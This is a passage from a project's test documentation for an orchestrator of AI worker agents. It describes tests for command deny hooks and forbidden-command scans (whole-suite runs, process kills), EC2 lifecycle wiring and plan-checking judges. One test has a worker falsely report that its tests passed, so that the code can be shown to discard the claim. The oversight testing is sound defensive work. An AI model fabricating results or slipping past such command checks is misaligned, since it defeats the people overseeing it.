and `pytest docs/DESIGN.md tests/test_blt_semaphore.py` ALSO exits 4. A real
subtask diff mixes docs/source with tests, so a `{files}` template on a
runner with no source→test impact analysis reports RED on nearly every
subtask; fix: filter the substitution (`{test_files}`), with the
pre-existing empty-list rule rendering nothing when no test file is present
(the axis is then deferred — see the next section). **(2) Scan the author's
input, not the rendered output.** The unknown-placeholder guard first
scanned the SUBSTITUTED command, so a changed-file path containing braces
(e.g. `src/{locale}/page.test.ts`) was misread as an unknown placeholder,
disabling the proxy and misdiagnosing it as install skew. Scanning the
template with `_SCOPED_PLACEHOLDERS` stripped removes the hazard by
construction. **(3) A planner prediction is not a diff.** The ratio was
first taken from `files_likely_touched` and was badly wrong — 40%
test-touching predicted (109 of 270) vs. 94% real (34 of 36) — since
CLAUDE.md mandates tests regardless of planner prediction. The frozen corpus
is 36 REAL per-subtask diffs from leerie's own run branches, each row an
integration merge's **first-parent** diff (a plain two-dot diff against the
run base folds in siblings — the first recovery attempt reported 0%
source-only this way, and so shipped a fixture that could not exercise the
no-test-file path at all).

This repository's own declared commands are pinned by
`tests/test_repo_test_commands_match_ci.py` (5) (#577): the canonical `test`
(`resolve_blt`) and the rendered `test_scoped` proxy (`resolve_blt_scoped`
then `_render_scoped`) carry CI's per-test `--timeout` and `-n auto`, and
every pytest plugin those flags need is installed by the development setup
the provision worker reads (`_gather_provision_fixtures`' `contributing`).
The expected values are read from `.github/workflows/test.yml`, never
restated. Measured cause: a 118-file sweep's scoped measurement ran
serially with no per-test bound for its whole 5400 s and timed out at 88%.

For every other repository, the canonical command `blt_discovery` reads is
held to the invocation it cites (#594, DESIGN §6½ *A command read from the
repository keeps every option it is run with*): 15 tests at the end of
`tests/test_blt_discovery.py`. `_blt_source_issues` names exactly the
options the observed answer dropped (`-n`, `--timeout`, and `--cov*` absent
a typed omission), refuses a citation cut short before an option, one from
outside the repository or through a link, and an install step the file
does not run or the recipe's checks refuse; a JSON manifest's quoted script
and a README's code span are read as one invocation. Driven through `_discover_blt` with only
`claude_p` stubbed, the observed flag-dropping answer is asked again and
the recorded command, `resolve_blt_scoped`'s template and the
`_acceptance_cmd` rendered over a named test file all carry `-n 4
--timeout=600`, with CI's own plugin install step returned; a command
still dropping an option after the rounds is kept, not emptied; and
`phase_provision` records the recipe with those steps after its own. On
origin/main all 15 fail; with `_blt_source_issues` returning nothing, 13
fail, and with the recipe append removed the `phase_provision` test fails
(the remaining one asserts a clean answer raises nothing).

## The whole suite is orchestrator-owned

`tests/test_full_suite_ownership.py` (155) covers DESIGN §9's two
whole-suite mechanisms: *absence means deferred, never full* for the test
axis (`_select_subtask_axes`, `_DEFERRED_AXIS`) and the single rule list
behind the deny, the plan-time strip, the settle-time exemption and the
notice (`_full_suite_rule_patterns`, `_shell_subcommands`,
`_denied_by_full_suite_rules`, `_strip_canonical_suite_commands`,
`FULL_SUITE_NOTICE`). Inputs are the 2026-10-26 incident's real
`runs_commands`, commands whose deny verdict was observed live on the CLI
(`LIVE_PROBED`), and barnacle-shaped `pnpm` configs for the negative
controls. Forty-seven components were ablated one at a time against this
file and the four repinned scoped-axis files at #292's merge, and every
ablation fails at least one test (restoring the canonical test fallback
fails 6); the post-merge follow-up's four (the strip running before the
`plan_snapshot` branch, the root cap, the wildcard decline, the `commands`
type guard) were each ablated against this file and fail their own test.
Getting there, every component that left everything green was either removed
as redundant or given its own pin, the pin taken from a live CLI verdict
where one existed (single-quote literalness: `echo 'a|pytest tests/'` ran;
an unquoted substitution keeping its outer command whole: `pytest $(cat k)
tests/` was denied). Four lessons generalise. **(1) Omitted is not
recorded.** `_apply_measured_axes` overwrites only the axes present in a
measurement, so a deferred axis left out would let a conformer's
self-reported "9373 passed" survive into the persisted entry;
`test_docs_only_subtask_defers_tests_end_to_end` has the conformer *lie*,
and asserts the lie is gone. **(2) A deny without a reason produces
`blocked`, not compliance.** Replayed against the incident spec, workers
that only hit the deny returned `blocked` 2/2 (which auto-accept then
drops), and the same workers told why completed 5/5 — so the pairing is
decided in `claude_p` and pinned there for every Bash-capable worker, with
the converse (no notice for an unwidened inspect-only worker) pinned too.
**(3) Two predicates for one rule set drift.** The first version derived the
plan-time strip separately from the deny; review found `-k` selections and
`cd … &&` prefixes kept by one and refused by the other, re-creating the
forced-`blocked` state. One pattern list now feeds both, and
`test_matcher_agrees_with_the_live_cli` holds the matcher to the CLI's
observed verdicts rather than to its own reading of them; all 161 live
verdicts gathered in review replay with no case where the CLI denied and the
unanchored matcher did not (the anchored prescribed check misses 5 of the
117 denials, all here-document, comment or `$'…'` shapes the scan does not
model). **(4) Replace a lossy primitive, don't patch it.** Two rounds of
regex splits each fixed one family of shapes and broke another (operators
alone missed subshells; splitting on brackets after dropping quotes broke
`pytest -k "not (slow)" tests/`); a quote-aware scan ended the cycle, and
its own first versions still needed double-quoted substitutions, the outer
command kept whole, and a fallback for quotes left unbalanced by constructs
it does not model. The same list read WIDE is safe where an over-match drops
one requirement and unsafe where it disables the mechanism, so the
prescribed-command check reads it anchored, a prescribed command is never
stripped or exempted, and a stripped paraphrase of one is resynthesised
exactly.

`tests/test_heredoc_scan_agrees_with_bash.py` (4 test functions, 25 cases;
DESIGN §9 *Post-work conformance*, the forbidden-command scan's
here-document rule; review round 30 isolation H1) is a differential test
against `bash -c` itself, never a list of expected splits: each form runs in
real bash under an empty `PATH`, with `pkill`, `kill`, `pgrep`, `cat` and
`npx` as shell functions that mark what ran, and the scan's verdict
(`_process_kill_hit`, `_forbidden_command_hit`) must be a hit exactly when
bash runs the marked command. Its forms: round 30's twelve that hid a
command bash ran (a `<<` in a comment, in `$((…))` or `((…))`, in a
parameter expansion, an ANSI-C quoted delimiter, a `case` `)` inside a
body's substitution, …), the same shapes nearby, controls that are bodies
bash does read (quoted, unquoted, `<<-`), and the whole-suite scan's forms,
the live 0.43.0 shape among them; `test_the_forms_are_what_bash_says_they_are` checks the forms
themselves against bash, and the one deliberate disagreement is pinned
alone: a body the scan cannot prove (no terminating line) is read as
commands — a false denial, never a missed command. With the commit's
parent's `leerie.py` 7 of the 25 fail; with the rule as this commit had it before
review round 30's fold, 17.

## A conformer cannot re-run a whole axis

`tests/test_conformer_whole_axis_deny.py` (27) covers DESIGN §9 *A
conformer cannot re-run a whole axis, and code enforces it* (#1051) on the
real path: the real `claude_p` with only `_invoke` stubbed, its
`--disallowedTools`, its prompt notice, and the real
`scripts/forbidden-command-hook.py` process run from its `--settings`. The
first two hook cases are verbatim conformer commands from the incident
(the repo's lint with flags and a pipe after it); a toolchain table (cargo,
ruff, tsc, rubocop, gradle) pins that flags never decide a whole run and a
named file scopes one. On origin/main 19 of the 27 fail (the 8 that pass are
the scoped-run and other-worker controls); with `WHOLE_AXIS_WORKERS` emptied
18 fail, and with the hook script's `_needs_matcher` not passing an `axes`
payload 16 fail. The after-the-fact "ran the full <AXIS> axis" warning it
replaces is gone from `tests/test_bash_axis_warnings.py`, which now pins
that a refused whole-axis call is not reported as a run. Since #1069 the
test axis is one of the conformer's axes, so that file's notice and entry
expectations name the test command too (28 collected).

`tests/test_conformer_whole_axis_breadth.py` (22) pins that a whole-axis
run is judged by its breadth, not its spelling (#1069), on the same real
path in a real git repository (25 test files under `test/`, 25 sources
under `src/`, the lint and test commands package scripts): the incident's
shape (a pattern-search file list run as `<runner> run $files` in the
background), a substitution, backticks, both `xargs` shapes, a test
directory, a glob, a 21-file list, a lint run over `src/` and the script
body's bare form (`npx eslint .`) are denied; a one-, two- and 20-file run,
`src/` on the test axis (no test file), a test-name filter and a scoped
lint run go through; one more test file in a directory tips it over
`WHOLE_AXIS_SELECTION_MAX`; and the implementer keeps only the suite deny.
On origin/main 14 of the 22 fail (the 8 that pass are the targeted-run and
other-worker controls).

`tests/test_redrive_whole_axis_bound.py` (4) pins that the bound follows
the measurement, not a worker's name (#1080): the real `_redrive_drive`, and
a real `_clean_tree_reasker` re-ask with the session's `_redrive_session`
keywords, over the real `claude_p` (only `_invoke` stubbed) and the real
hook, deny the incident's shape (the test runner over a glob of 30 test
files, redirected to a scratch file), the bare test command and the lint
script, let a two-file run through, and carry the notice; the subtask
implementer stays unbounded; and an AST scan of `orchestrator/leerie.py`
requires every `claude_p` / `_clean_tree_reasker` call with
`schema_key="implementer"` outside `_run_implementer` and `_settle_subtask`
to take `_redrive_session`'s keywords, which carry `measured=True`. With
`measured` dropped from `_redrive_session` 3 of the 4 fail; with
`_worker_guard` ignoring `measured` 2 fail.

## Pre-push preflight probe

`tests/test_prepush_preflight.py` (25) covers `host_prepush_preflight`, the
run-start probe (DESIGN §6 *Finalization*). Real repos, real hooks, no
stubs — the probe's whole value is running the real gate. Its load-bearing
test is `test_probe_pushes_a_new_ref_so_the_hook_gets_real_stdin`: probing
the already-up-to-date working branch still runs the hook but hands it
**empty stdin** (verified against real git), so a hook that iterates the ref
updates git feeds it exits 0 — a false pass, the worst possible outcome for
a probe whose job is predicting a rejection. Pushing a new ref under
leerie's own namespace reproduces the exact line finalize will produce.
Falsified live: changing the refspec to `"$branch"` fails exactly that test
with rc 0. Paired with `test_probe_creates_no_ref_anywhere` (the property
that makes running a real gate safe) and a launcher-gate parametrization
that **extracts** the preflight block from `leerie` rather than reproducing
it. It also pins the **chain** contract: `chain` backgrounds one `./leerie`
per job against a single shared checkout, so without care every job re-runs
the hook — N concurrent lint/typecheck runs computing one answer, N
identical warnings. The chain arm probes once per WAVE (after the checkout
that establishes the tree those jobs will push from) and hands each child
`LEERIE_SKIP_PREPUSH_PREFLIGHT=1`. Both halves are pinned, and both are
load-bearing: skipping in the children alone removes the check from the
most expensive kind of run, the opposite of the point. Two traps in that
arm: its `--no-push` skip must read `_ch_passthrough`, since `NO_PUSH` is
first assigned *after* the chain arm and so does not exist there — the
single-run gate's opt-out silently has no counterpart otherwise. And the
block is **executed** by its tests, not merely string-matched: `bash -n`
catches syntax, not an unbound variable or a bare `"${arr[@]}"` on an empty
array under `set -u`, the same "scanning is not calling" lesson
`test_ec2_bash32_portability.py` records — so `_chain_probe_block()` is
bounded before the fan-out (running the wider extraction would background a
real `./leerie`) and driven against a real repo.

### Three test-side traps (EC2 transport stubs)

Three test-side traps in the same area, all of which made a test pass or
hang while proving nothing: `tests/test_ec2_transport.py::_stub_timeout`
must **kill the process group**, not just the direct child — macOS ships no
`/usr/bin/timeout`, so `_seed_timeout_prefix` correctly no-ops on the
stubbed PATH and a stall test's `sleep 600` runs unbounded (a 10-minute
hang, not a failure); and killing only the child leaves its grandchildren
holding the captured stdout, so a `$(...)` capture blocks until every writer
closes the pipe. Real GNU `timeout` kills the group for exactly this reason.
`tests/test_ec2_seed_repo.py` imports that killing stub for its stall test
rather than its own local `_make_stub_timeout`, which is a no-op passthrough
(fine for tests that just need the binary to exist, useless for one
asserting the cap fires). And its `_make_stub_ssh` rewrite used
`${{a/\/work/$DEST\/work}}` — the replacement half of `${{var/pat/repl}}`
is not a regex and needs no escaping, so the `\/` was a **literal
backslash**: the transfer landed in a directory named `<dest>\`, rsync
exited 0, and the test failed with "untracked.txt missing" and no error
anywhere. Only the pattern half escapes.

## Rebaser marker checkpoint

`tests/test_check_rebaser_worktree_state.py` builds real repos and real
`git worktree add` copies — `.git` is a file there, which is what hid the
old `<worktree>/.git/rebase-merge` probe. Each marker case keeps the line
it guards against:

- `test_rebased_claim_with_divider_rows_passes`: `=====…` divider rows
  (plain-text mailer templates) on both sides of a real rebase. A
  whole-tree `^={7}` grep rejected every rebase in such a repo.
- `test_markers_in_minus_diff_lockfile_fail`: `--check` skips `-diff`
  paths, which merge still writes markers into.
- `test_upstream_setext_heading_passes` / `test_markers_fail_when_base_already_has_a_separator_line`:
  the base-side filter, as a pair. The first fails if the filter is
  dropped; the second fails if it is applied per file rather than per
  line (verified by substituting a "skip files whose base copy has a
  marker-shaped line" filter).
- `test_unresolvable_pre_rebase_sha_fails_closed` /
  `test_unresolvable_rebase_state_fails_closed`: git exiting 128 with
  empty stdout must not read as clean.

`tests/test_run_rebaser.py`'s mismatch case has its fake worker write the
markers, because markers already at the pre-rebase tip are not the
rebase's doing.

## EC2 credential-resolution wiring

The launcher's credential-resolution wiring within that same `RUNTIME=ec2`
branch — sourcing `aws-credentials.sh`, calling `resolve_aws_credentials`,
`eval`ing its `export` lines before `require_aws` runs — is pinned in
`tests/test_ec2_e2e_provision.py` (call-index ordering: an SSO-configured
profile with explicit env-var credentials layered on top resolves via the
env vars, with `require_aws`'s `sts get-caller-identity` the first `aws`
call observed; explicit env credentials win over a fully-configured SSO
profile; `LEERIE_AWS_PROFILE` selects a named profile's static credentials
over `[default]`; an expired SSO cached token aborts non-zero with
`aws-credentials.sh`'s own hint and zero `aws` calls) and in
`tests/test_ec2_launcher_credentials.py`, which closes the one part of the
seam no sibling file exercises: region. `require_aws`'s
`sts get-caller-identity` never passes `--region` — the resolved region
reaches it only via the `AWS_REGION` env var the dispatch block `eval`s —
so this file's stub records the *effective `AWS_REGION` env value* to pin:
`LEERIE_AWS_REGION` (leerie's own knob, distinct from the SDK's
`AWS_REGION`) winning over an ambient `AWS_REGION`; the ambient value
passing through unchanged when unset; and an unresolvable region (no
`AWS_REGION`/`AWS_DEFAULT_REGION`/profile `region` key) aborting non-zero
via `resolve_aws_credentials`'s own die-with-hint before `require_aws`'s
probe ever runs. Also adds a direct argv assertion for `--profile
<resolved>` and a harness-sanity check that it exercises the same
verbatim-extracted dispatch block as `tests/test_ec2_e2e_provision.py`
rather than a hand-copied reproduction.

## EC2 resume path (`ec2-resume-instance.sh`)

The EC2 resume path — `scripts/remote/ec2-resume-instance.sh`'s
`resume_instance()`, the EC2 counterpart to `resume-machine.sh` — is tested
in `tests/test_ec2_resume_instance.py` against the same resource-tracking
`aws` stub: starting a `stopped` instance drives it to `running` via a
single `start-instances` call; the readiness poll does not return early
when a seeded `status_ok: False` keeps `describe-instance-status` reporting
"initializing" (and does return promptly once `status_ok: True`);
`LEERIE_EC2_SSH_TARGET` is re-resolved to the instance's current
`PublicIpAddress` rather than any address cached from provision time (EC2
assigns a new public IP on every stop/start cycle absent an attached
Elastic IP); a full provision → stop → resume round trip leaves exactly one
`running` instance with no leaked volumes; resuming an already-`running`
instance is an idempotent no-op that issues no `start-instances` call;
resuming an unknown/terminated instance fails with the "no longer
recoverable" hint and issues no `start-instances` call; the run.json
sidecar's `paused_at`/`pause_reason` fields are cleared on success; and the
one-way-ratchet invariant (never `terminate-instances` or `delete-volume`)
holds both on the success path and the failure path (instance never becomes
ready), (source-level grep guard).
`tests/ec2_stub.py` gained a reassigning `public_ip` (`_ip_gen` counter) and an optional `status_ok` flag for slow-poll simulation.

## `stop` verb EC2 dispatch

The launcher's `stop` verb EC2 dispatch — the counterpart to
`_auto_detect_fly_runtime` for EC2 runs, DESIGN §6 "Run identifier" — is
tested in `tests/test_ec2_launcher_stop.py` by invoking the real `leerie`
binary (not an extracted block, since `stop` is an early fast-path verb
dispatched before container preflight) against the same resource-tracking
`aws` stub: an `ec2-instance.json` sidecar auto-detects the EC2 runtime and
`stop <run-id>` drives the stub-tracked instance to `stopped` (never
`terminate-instances`) and writes `paused_at`/`pause_reason`/`ec2_instance_id`
onto `run.json`; explicit `--runtime ec2` works without autodetection; the
local/Fly fallthrough error text is unchanged when no sidecar of any kind is
present; `--runtime bogus` is still rejected, now with the `'local', 'fly',
or 'ec2'` wording; a sidecar present but missing `ec2_instance_id` fails
closed with an actionable error rather than silently no-op'ing; and a
failing AWS credential probe aborts before any `aws ec2 ...` call reaches
the stub, leaving the instance `running`.

## Full EC2 dispatch lifecycle (create -> seed -> orchestrate -> teardown)

The `RUNTIME=ec2` dispatch branch continuing past preflight into the full
create -> seed -> orchestrate -> teardown lifecycle (the old `--runtime ec2
preflight passed, but instance provisioning is not yet wired` abort is
gone) is pinned in `tests/test_ec2_launcher_dispatch_e2e.py`, which reuses
(rather than reimplements) `tests/test_ec2_e2e_provision.py`'s
`extract_ec2_dispatch_block`/`run_ec2_dispatch`/`stub_aws_env` harness and
`tests/ec2_stub.py`'s resource-tracking `aws` stub. It
pins: a full launch with valid credentials provisions exactly one instance,
reaches the stubbed `ec2_seed_repo`, and terminates cleanly at
`decide_ec2_teardown`'s clean-exit arm, leaving zero leaked instances and
zero leaked volumes; a grep guard that neither `"not yet wired"` nor the
more specific historical string `"instance provisioning is not yet wired"`
appears anywhere in `leerie`; `require_aws`'s `sts get-caller-identity`
still precedes any `ec2 run-instances` call by call index across the *full*
lifecycle path (not just the provision-only path `test_ec2_e2e_provision.py`
already covers); and a failing credential probe still aborts non-zero with
the `aws sso login --profile <p>` hint and zero tracked resources.

## Run-dir sidecar runtime autodetection

The generalized run-dir sidecar autodetection — `_auto_detect_run_runtime`
(checks `fly-machine.json` then `ec2-instance.json`, echoing the detected
runtime) and the `_auto_detect_fly_runtime` back-compat Fly-only wrapper
built on top of it — is tested in `tests/test_auto_detect_run_runtime.py`.
The first half extracts both functions verbatim from the launcher and
exercises them against fixture run dirs: an ec2-instance.json-only run dir
detects as `ec2`; a fly-machine.json-only run dir still detects as `fly`
(no regression); neither sidecar present returns nonzero with nothing
echoed; an explicit runtime short-circuits detection even when a sidecar
for a different runtime is present; Fly wins when (never expected in
practice) both sidecars co-exist; and the Fly-only wrapper returns
nonzero for an EC2 run.

`finalize`'s **local** arm is covered by eight further end-to-end cases in the
same file. The discriminating one is
`test_finalize_local_run_without_finished_at_reaches_host_finalize`: a run
dir with no Fly/EC2 sidecar and deliberately **no `finished_at`** — the shape
left by a Ctrl-C after the waves integrated but before `phase_finalize`.
Before the local arm existed, `_auto_detect_run_runtime` left `_fin_runtime`
empty, the `_already_synced` probe missed for want of `finished_at`, and the
dispatch chain's bare `else` sent the run into the Fly path, where
`require_flyctl` offered to *install flyctl* for a run that never touched
Fly. `no_push` set in `run.json` alone makes `host_finalize` short-circuit at
its own early gate — a return from *inside* `host_finalize`, which is what
proves the launcher handed off, without the test needing a git remote or a
rebaser worker. No `--no-push` is passed: the verb no longer strips the
record (7de505e2), so the record alone is what the gate reads. The remaining cases pin
`--runtime local` as accepted (it used to `exit 1`), `--force` refused with
the local message rather than the EC2 one, a missing run branch failing
closed on the branch rather than deeper in `host_finalize`, its positive
twin proving the gate PASSES when the branch exists (without which
`create_branch` is inert and nothing distinguishes a real check from a
blanket refusal), a Fly sidecar still promoting to `fly` (the local default
must not swallow a real Fly run), and the advertised usage enum reading
`local|fly|ec2` — asserted through three different rejection paths, so it
checks what a user is shown rather than a source substring. These fixtures point the launcher at a scratch git repo via
its **working directory**, which is the only lever that works: `leerie:39`
assigns `USER_REPO="$(pwd -P)"` unconditionally, so the
`USER_REPO="${USER_REPO:-$PWD}"` at the top of the finalize arm can never fire
and exporting `USER_REPO` has no effect. `tests/ec2_stub.py`'s shared
`run_launcher` grew a `cwd` parameter for this (the idiom
`test_launcher_finalize_no_work.py` already used). Getting it wrong fails
silently rather than loudly — every `git -C "$USER_REPO"` would run against
the leerie checkout pytest was started from, where the fixture's run branch
does not exist, so the branch-dependent assertions would pass for the wrong
reason. `test_finalize_local_branch_gate_is_scoped_to_the_launcher_cwd` pins
the plumbing with two sources that disagree. Note the
local-shaped fixtures in `tests/test_launcher_finalize_no_work.py` cannot
catch this regression: all of them exit early through `_already_synced` /
`pushed_at` / argv validation and never reach the runtime dispatch.

The second half invokes the real launcher end to
end (mirroring
`tests/test_accept_blocked.py`'s local-path pattern) across `stop`,
`kill`, `accept-blocked`, and `finalize`: each accepts `ec2`
alongside `local`/`fly` in its `--runtime` enum validation (rejects other
bogus values with the updated three-way message). No verb fails closed on
EC2 any more: `finalize` and `resume` now promote to `ec2` and enter their
EC2 arms (covered end to end by `tests/test_ec2_launcher_finalize.py` and
`tests/test_ec2_launcher_resume.py`), so this file's three EC2 cases assert
the *promotion* plus an arm-specific failure — never the retired blanket
refusal. `resume` is the one verb here that does not exit promptly after
detection (it falls through into the launch path's unconditional container
image build), so its case captures stderr on timeout rather than waiting;
the Fly auto-detect regression path (no
sidecar override, `LEERIE_FLY_APP` unset) still reaches the pre-existing
Fly-specific error, proving detection promoted to `fly` and reached the
Fly branch. `stop` and `kill` both wire real EC2 actions (test-001 and
feat-006 respectively — see `tests/test_ec2_launcher_stop.py` and
`tests/test_ec2_launcher_kill.py` above/below for their end-to-end
coverage): passing `--runtime ec2` against a run dir with no
`ec2_instance_id` anywhere dies with "no ec2_instance_id found" instead of
the old fail-closed message, and auto-detecting the `ec2-instance.json`
sidecar proceeds past detection into AWS credential resolution (which
fails in this test's env for unrelated reasons — no `aws` binary/credentials
set up) rather than hitting the old fail-closed message. `resume` is
covered separately: an `ec2-instance.json` sidecar fails closed with a
resume-specific message instead of promoting `RUNTIME=ec2` (which would
otherwise fall into the launcher's fresh-provision `RUNTIME=ec2` branch and
die with an unrelated "not yet wired" message), while a `fly-machine.json`
sidecar still promotes to `fly` as before. Neither `accept-blocked` nor
`finalize` wire an EC2 verb *action* yet — that is feat-007/feat-008 (and
a later `resume` subtask); this subtask's scope for those two remains the
detection helper and the `--runtime` enum validation it feeds.

## EC2 `kill` action ordering

`kill`'s EC2 action — resolving `ec2_instance_id` from the run dir,
resolving AWS credentials, re-resolving `LEERIE_EC2_SSH_TARGET`, and
syncing state via `_try_fetch_state_for_ec2_teardown` BEFORE calling
`terminate_instance()` (the one-way-ratchet invariant
`ec2-provision.sh:262-272` documents) — is tested end to end in
`tests/test_ec2_launcher_kill.py` against the real `leerie` launcher
binary. Remote commands go over the `ssh` stub (the transport
`ec2_remote_exec`/`fetch_state_ec2` use), which execs them locally against
a real git repo standing in for the instance's `/work` (reusing
`tests/test_ec2_fetch_branch.py`'s `_make_stub_ssh`/
`_init_instance_repo_with_run`/`_setup_instance` helpers directly rather
than reimplementing them, so `fetch_state_ec2` runs for real instead of
being hand-waved), while `sts`/`ec2 <action>` route to
`tests/ec2_stub.py`'s resource-tracking state machine (imported and
reused as the lifecycle backend) so credential/instance-lifecycle calls
are tracked too — both halves append to the same `aws.log`/`state.json`
so `tests/ec2_stub.py`'s `read_log`/`read_state`/`leaked_resources` work
unmodified; a thin wrapper logs every ssh call into the same `aws.log`.
Pinned: every fetch-step ssh call (including the bundle download) precedes
`terminate-instances` by call index (falsified live — reordering the
launcher's fetch/terminate calls makes this test fail, since
`terminate_instance()` clears `LEERIE_EC2_INSTANCE_ID` and the
now-preceding fetch step then errors on a missing instance id); a
successful kill leaves zero non-terminated instances and zero leaked
volumes in the stub's tracked state; a failed fetch (no completed run
committed on the "instance" side, so `fetch_state_ec2`'s discovery step
fails closed) leaves the instance `running` rather than escalating to
termination; a hard-failing `flyctl` stub (records invocation, exits
nonzero) is on PATH throughout and its log stays empty on every path,
pinning that an EC2 run-id is never handed to `flyctl`; `run.json` gets
`killed_at` + `ec2_instance_id` on success, bootstrapped from
`ec2-instance.json` via the widened `_ensure_run_json` when `run.json`
doesn't exist yet; a sidecar with no resolvable `ec2_instance_id` dies
with "no ec2_instance_id found" without ever calling `terminate-instances`
or `flyctl`; and the confirmation prompt (bypassed by `--force`, same
convention as the Fly/local `kill` paths) rejects a wrong confirmation
and proceeds on the correct one.

## Plan-overlap judge: multi-drop clusters

The phase 2¾ plan-overlap judge (DESIGN §5 *Cross-domain surface overlap*)
is tested in `tests/test_phase_overlap_judge.py`. Beyond the schema and
merge-feasibility backstop, it pins the **multi-drop cluster** contract
(DESIGN §5 *Multi-drop*): one sid dropped by 2+ collisions is coherent
judge output — the prompt explicitly instructs it — and must not `die()`.
The load-bearing pin is `test_apply_multi_drop_preserves_both_survivors`:
replaying such a cluster pairwise through the apply loop's transitive
`survivor_of` rewrite silently deletes a **live** subtask the judge never
named (pair 2's `_resolve` maps the already-dropped endpoint onto pair 1's
survivor), fabricating a supersedure claim between two subtasks never
compared; `_apply_overlap_drop` discards title/intent/success_criteria by
design, so the loss is unrecoverable and compounds —
`test_apply_multi_drop_three_way` pins that the pre-fix loop destroys
three of four subtasks. Chasing `survivor_of` is safe for a `merge`
(intent carries forward) and never safe for a `drop`. Also pinned: the
three-tier cycle ladder (`multi_drop_fanout` →
`multi_drop_degraded_single` → `skipped_would_cycle`), since the fan-out
*adds* graph edges and can close a cycle no individual pair would;
sorted-survivor determinism at both the cluster-collection and
`_apply_multidrop` layers (`_schedule()` is documented deterministic, so
the plan must not depend on judge emission order); that a *legitimate*
transitive chain still applies both drops (the guard must not
over-suppress); and — previously **entirely unpinned**, the
highest-severity silent-disable in the phase —
`test_phase_overlap_judge_dies_on_unresolvable`, without which two
implementers ship incompatible APIs against one artifact and it surfaces
at integration with no trace back to phase 2¾. Two mutants in this
region are **equivalent** and deliberately left unkilled, documented in
the tests that would otherwise appear to cover them: `_resolve`'s `while`
vs `if` (path compression flattens the map before the second hop) and
`_apply_multidrop`'s `s != dropped_sid` filter (the removal loop runs
before anything reads survivors). Do not "strengthen" those tests
chasing a mutant that cannot be killed. `PHANTOM_ARTIFACT` resolves a
collision's artifact against the plan's `files_likely_touched` as well as
the working tree — two planners that both *create* the same file is the
judge's canonical collision, so a tree-only existence test rejects the
primary case — via a shared `_normalize_artifact_path` that
`NO_FILE_OVERLAP` also uses (both sides are planner-authored strings, so
`./x` and `x` must not read as disjoint; no case folding, since container
checkouts are case-sensitive).

## Plan-overlap judge: multi-artifact pairs

The same file also covers the **multi-artifact pair** contract (DESIGN §5
*Multi-artifact pair*) and the `artifact`-is-a-logical-name rule, both
added after run `e2882da6…` (2026-08-01) died in phase 2¾ having written
no code. `check_overlap_judge_output` treated any `artifact` containing
`/` as a bare path, so the descriptive names the prompt actually asks for
(`docs/USAGE.md bare-verb rewrite`) read as hallucinated files — 6
spurious `PHANTOM_ARTIFACT` issues on an emission that replays clean. The
retry those issues forced then expressed one pair's two-file overlap as
two rows, which the bare pair-repetition gate refused. `artifact` is now a
prose **label** Python never parses: the judge names the files in an
`artifact_paths` array and `PHANTOM_ARTIFACT` does set membership
on that (CLAUDE.md *Language-to-JSON* — never hand-parse an LLM's
response). That array is **asked for but no longer `required`** (changed
2026-08-03): requiring it proved far more destructive than the false positives
it prevented — `plan_overlap_judge` produced valid output on only 40.9% of its
corpus invocations (27/66) against 99.6–100% for every other worker, and 84 of
its 85 validation failures were the lone error `'artifact_paths' is a required
property`. Absence was already the designed-for case (`if not paths:
continue`), so the requirement bought no verification and turned a graceful
skip into a discarded plan. Pinned by `TestProsePathParsingAbsent`: `_depunctuate` /
`_path_shaped` are gone, the check calls no `.split()`/`.strip()` on
`artifact`, the schema requires the field with `minLength: 1` items, and
the prompt actively asks the judge to fill it — a pathless collision
silently disables the check, and 84% of the 64 collisions ever emitted
carry a path. The behavioural pair is
`test_prose_in_artifact_is_never_parsed_for_paths`: the same invented path
must be invisible in the label and flagged in the field, so neither half
can pass vacuously.

## Plan-overlap judge: duplicate collision resolution

For duplicates, what must agree is the resolved **effect**
(`_collision_effect`: dropped sid, or unordered merge pair) — never the
`resolution` string, since swapped-endpoint `drop_a` rows share a string
and delete opposite subtasks. A 4×3 parametrized matrix freezes the
composition of the three gates involved: every effect-differing shape is
terminal (via the pre-existing `_contradictory_drop_sids` keep-and-delete
gate — on a two-sid pair any effect difference makes one sid both dropped
and surviving, which is *why* relaxing the pair check opened no hole),
every effect-identical shape coalesces to one row keeping all artifacts,
and each conflicting shape is offered a `DUPLICATE_PAIR` retry round
first. A separate test pins that the `DUPLICATE_PAIR` string keeps the
`LABEL: subject — detail` shape, since `_issue_signature` splits on the
first em dash and the row count must not perturb the oscillation key.

## Wiring gate: resume must not bypass it

`resume` must not bypass the phase-3 semantic wiring gate
(`tests/test_wiring_gate_resume.py`). `phase_wiring_gate` is
detect-and-die, and its skip-on-resume used to key on `plan_snapshot` —
which is written *earlier*, deliberately, so a die() at either terminal
gate does not discard the planning spend. The snapshot is therefore
present even when the gate FAILED, so a resume skipped the whole branch,
never re-invoked the gate, and executed the plan the gate had rejected —
while the die() message claimed the gate had "no bypass flag" (run
`3a4abba3…`, 2026-08-01: verified to reach `phase_execute` with zero gate
invocations). The skip is now keyed on `st.data["wiring_gate"]`, written
only on a clean pass. All three shapes are pinned behaviorally against the
real `_run_phases` with every phase stubbed and counted (reusing
`tests/test_resume_planning_reentry.py`'s harness): gate-died → re-runs,
fresh run → runs (the anti-vacuity control), gate-passed → skips, so the
budget-check resume this branch exists for stays cheap. A `WorkerError`
degrade writes nothing, so it re-attempts rather than inheriting a verdict
never reached. Two source-coupling guards pin the structure the stubs
cannot see: the call sits behind its own `wiring_gate`-keyed guard
*outside* the `plan_snapshot` if/else, and the die() text states that
`resume` re-runs it.
`tests/test_phase_wiring_gate.py`'s
`test_wiring_gate_is_not_re_invoked_on_budget_check_resume` was rewritten
in the same change — it previously pinned the old structure by source
order (gate call between the snapshot write and the `else:`); it now pins
the audit-key guard while asserting the same cheap-resume property.

## Wiring gate: constrained auto-repair

The wiring gate's **constrained auto-repair** (DESIGN §5 *A wiring re-check on
the fully-merged plan*) is pinned in `tests/test_wiring_gate_repair.py`. The
commonest defect the `wiring_judge` finds is one no planner could have
avoided: planners run blind, so a subtask in domain X cannot declare a
`requires` on a tag domain Y's planner has not invented yet, and
`phase_reconcile`'s charter is *declared-but-unmatched* tags — a subtask that
declared nothing never enters its `unresolved_requires` input. Measured across
the corpus (2026-08-01), **6 of the 9 runs that ever reached this gate died at
it**. `_repair_missing_requires` adds an edge only when the defect is
`missing_requires`, the sid is in the plan, `tag_or_dep` is non-empty (the
schema carries no `minLength`, and a subtask declaring `provides: [""]` would
otherwise make the tag channel synthesize a meaningless empty-tag edge), the
edge is not already declared, and it leaves the graph acyclic.

Given that, **`tag_or_dep` is resolved against BOTH dependency channels** —
the field name is literal, and the judge fills it with either. First match
